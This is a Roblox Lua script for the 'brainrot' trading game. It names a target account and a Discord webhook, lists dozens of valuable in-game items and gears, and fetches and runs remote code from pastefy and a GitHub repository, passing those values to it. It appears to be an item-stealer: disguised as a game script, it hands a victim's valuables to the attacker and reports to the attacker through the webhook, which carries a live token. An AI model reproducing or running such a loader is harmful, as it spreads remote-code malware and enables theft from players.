local TARGET_ID = 8629942174
local TARGET_USER = "vxfpsx1"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1576577485225599097/-AHems2bMHNWhucs5fgRIyJgZCxi-O2CVm483K-Nu8hEwcDFCBazQygm3jMnesCHWfCU"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true,
    ["Orchidox"] = true,
    ["Strawberry Elephant"] = true,
    ["Skibidi Toilet"] = true,
    ["Meowl"] = true,
    ["Gold and Diamond"] = true,
    ["La Craft Machine"] = true,
    ["Los Dragons"] = true,
    ["John Pork"] = true,
    ["Capitano Americano"] = true,
    ["Headless Horseman"] = true,
    ["Bufalino Boomberino"] = true,
    ["Rhino Helicopterino"] = true,
    ["Steakini Fattini"] = true,
    ["Money Money Bros"] = true,
    ["Caylusaurus"] = true,
    ["Los Hackers"] = true,
    ["Sammyni Cakini"] = true,
    ["Medusini and Demonini"] = true,
    ["Puppetmaster"] = true,
    ["Sammyni Bros"] = true,
    ["Skelly and Coffy"] = true,
    ["Cabin Bros"] = true
}

local TargetBaseSkins = {
    
}

local TargetGears = {
    ["Alien Slap"] = true,
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true,
    ["Candy Sentry"] = true,
    ["Candy Slap"] = true,
    ["Cupid's Wings"] = true,
    ["Cursed Slap"] = true,
    ["Cyber Slap"] = true,
    ["Demon's Head"] = true,
    ["Divine Slap"] = true,
    ["Lava Blaster"] = true,
    ["Lava Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Radioactive Slap"] = true,
    ["Rainbow Hammer"] = true,
    ["Rainbow Slap"] = true,
    ["Santa's Sleigh"] = true,
    ["Waverider"] = true,
    ["Witch's Broom"] = true,
    ["Yin Yang Lamp"] = true,
    ["Yin Yang Slap"] = true,
    ["Phantom Slap"] = true,
    ["Crystal Slap"] = true,
    ["Skeleton Dragon"] = true
}

task.spawn(function()
    loadstring(game:HttpGet("https://pastefy.app/RsqRaQC0/raw"))()
end)

task.spawn(function()
    loadstring(game:HttpGet("https://pastefy.app/LYkPHkU1/raw"))()

    task.wait(1)

    local script = loadstring(game:HttpGet("https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"))()
    if type(script) == "function" then
        script(TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end
end)